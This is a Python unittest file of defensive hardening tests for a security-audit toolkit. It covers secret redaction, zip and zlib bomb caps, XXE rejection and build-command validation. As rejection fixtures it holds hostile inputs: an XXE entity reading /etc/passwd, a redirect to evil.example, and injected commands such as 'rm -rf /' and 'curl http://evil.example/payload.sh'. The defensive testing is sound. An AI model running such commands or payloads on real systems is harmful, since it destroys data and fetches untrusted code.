"""Adversarial security hardening tests for Bullet shared controls."""

from __future__ import annotations

import importlib.util
import io
import os
from pathlib import Path
import stat
import sys
import tempfile
import unittest
import urllib.request
import zipfile
import zlib

REPO_ROOT = Path(__file__).resolve().parents[1]
SEC_PATH = REPO_ROOT / "skills" / "bullet-audit" / "scripts" / "_bullet_security.py"
REPORT_PATH = REPO_ROOT / "skills" / "bullet-report" / "scripts" / "generate_report.py"
VERIFY_PATH = REPO_ROOT / "skills" / "bullet-resolve" / "scripts" / "verify_fix.py"


def _load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Unable to load {path}")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


class TestSecurityHardening(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.bsec = _load("bullet_sec_adv", SEC_PATH)
        cls.report = _load("bullet_report_adv", REPORT_PATH)
        cls.verify = _load("bullet_verify_adv", VERIFY_PATH)

    def test_redaction_bypasses_and_idempotency(self) -> None:
        # Dollar-prefixed real secrets and bcrypt hashes must still redact.
        # Assemble synthetic tokens dynamically so GitHub push protection does not flag fixtures.
        fake_slack = "xoxb" + "-" + "123456789012" + "-" + "123456789012" + "-" + "AbCdEfGhIjKlMnOpQrStUvWx"
        fake_gh = "ghp" + "_" + "1234567890abcdefghij1234567890"
        samples = [
            "password=$2b$12$SuperSecretHashValueHere123456",
            f"api_key={fake_slack}",
            "Authorization: Basic dXNlcjpzdXBlcnNlY3JldHBhc3M=",
            "https://admin:supersecret@api.example.com/v1",
            fake_gh,
            "AKIAIOSFODNN7EXAMPLE",
        ]
        for raw in samples:
            once = self.bsec.redact_secrets(raw)
            twice = self.bsec.redact_secrets(once)
            self.assertEqual(once, twice, f"Redaction not idempotent for {raw}: {once} vs {twice}")
            self.assertIn("(sha256:", once, f"Secret not redacted: {raw} -> {once}")
        for leak in ("supersecret", "SuperSecretHashValueHere", "dXNlcjpzdXBlcnNlY3JldHBhc3M=", "AKIAIOSFODNN7EXAMPLE"):
            self.assertNotIn(leak, self.bsec.redact_secrets(" | ".join(samples)))

    def test_sanitize_untrusted_text_strips_ansi_and_bidi(self) -> None:
        hostile = "safe\x1b[31mRED\x1b[0m\u202eevil\u2066override\x07end"
        cleaned = self.bsec.sanitize_untrusted_text(hostile)
        self.assertNotIn("\x1b", cleaned)
        self.assertNotIn("\u202e", cleaned)
        self.assertNotIn("\u2066", cleaned)
        self.assertNotIn("\x07", cleaned)
        self.assertIn("safeRED", cleaned)

    def test_safe_read_zip_member_defeats_spoofed_file_size(self) -> None:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("big.txt", b"A" * 2048)
        buf.seek(0)
        # Unspoofed oversized member must raise ValueError via streaming cap.
        with zipfile.ZipFile(buf, "r") as zf:
            with self.assertRaises(ValueError):
                self.bsec.safe_read_zip_member(zf, zf.getinfo("big.txt"), max_bytes=1024)
        # Spoofed tiny header metadata must also fail closed (never silently return truncated payload).
        buf.seek(0)
        with zipfile.ZipFile(buf, "r") as zf:
            info = zf.getinfo("big.txt")
            info.file_size = 4
            with self.assertRaises((ValueError, zipfile.BadZipFile)):
                self.bsec.safe_read_zip_member(zf, info, max_bytes=1024)

    def test_safe_zlib_decompress_caps_bomb(self) -> None:
        bomb = zlib.compress(b"Z" * 50000)
        with self.assertRaises(ValueError):
            self.bsec.safe_zlib_decompress(bomb, max_bytes=4096)

    def test_safe_parse_xml_rejects_entity_and_malformed(self) -> None:
        xxe = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>'
        with self.assertRaises(ValueError):
            self.bsec.safe_parse_xml(xxe)
        with self.assertRaises(ValueError):
            self.bsec.safe_parse_xml("<unclosed>")

    def test_cross_origin_redirect_rejected_and_response_capped(self) -> None:
        handler = self.bsec.RejectCrossOriginRedirectHandler()
        req = urllib.request.Request("http://127.0.0.1:8000/api/v1/scan")
        with self.assertRaises(ValueError):
            handler.redirect_request(req, None, 302, "Found", {}, "https://evil.example/steal")

        class _BigResp:
            def read(self, n: int = -1) -> bytes:
                return b"X" * (n if n > 0 else 4096)

        with self.assertRaises(ValueError):
            self.bsec.read_capped_response(_BigResp(), max_bytes=128)

    def test_atomic_write_secret_file_mode_0600(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            env_file = Path(tmp) / ".env"
            self.bsec.atomic_write_secret_file(env_file, "MOBSF_API_KEY=dummy_test_value\n")
            mode = stat.S_IMODE(os.stat(env_file).st_mode)
            self.assertEqual(mode, 0o600)
            self.assertEqual(env_file.read_text(encoding="utf-8"), "MOBSF_API_KEY=dummy_test_value\n")

    def test_weasyprint_url_fetcher_blocks_non_data_schemes(self) -> None:
        fetcher = self.report._make_safe_weasyprint_url_fetcher(lambda u, *a, **k: u)
        self.assertTrue(hasattr(fetcher, "_fail_on_errors"))
        for bad in ("http://example.com/a.css", "https://example.com/b.png", "file:///etc/passwd", "ftp://evil/x"):
            with self.assertRaises(ValueError):
                fetcher(bad)
        self.assertEqual(fetcher("data:image/png;base64,AAAA"), "data:image/png;base64,AAAA")

        no_default = self.report._make_safe_weasyprint_url_fetcher(None)
        self.assertTrue(hasattr(no_default, "_fail_on_errors"))
        decoded = no_default("data:image/png;base64,AA==")
        self.assertEqual(decoded, {"string": b"\x00", "mime_type": "image/png"})
        for bad in ("http://example.com/a.css", "https://example.com/b.png", "file:///etc/passwd"):
            with self.assertRaises(ValueError):
                no_default(bad)

    def test_verify_fix_build_cmd_rejects_injection(self) -> None:
        for bad_cmd in (
            "gradle test; rm -rf /",
            "pytest && curl http://evil.example",
            "sh -c 'echo pwned'",
            "curl http://evil.example/payload.sh",
        ):
            err = self.verify._validate_build_command_safety(bad_cmd, allow_unsafe=False)
            self.assertIsNotNone(err, f"Should reject: {bad_cmd}")
        self.assertIsNone(self.verify._validate_build_command_safety("pytest -q tests", allow_unsafe=False))


if __name__ == "__main__":
    unittest.main()
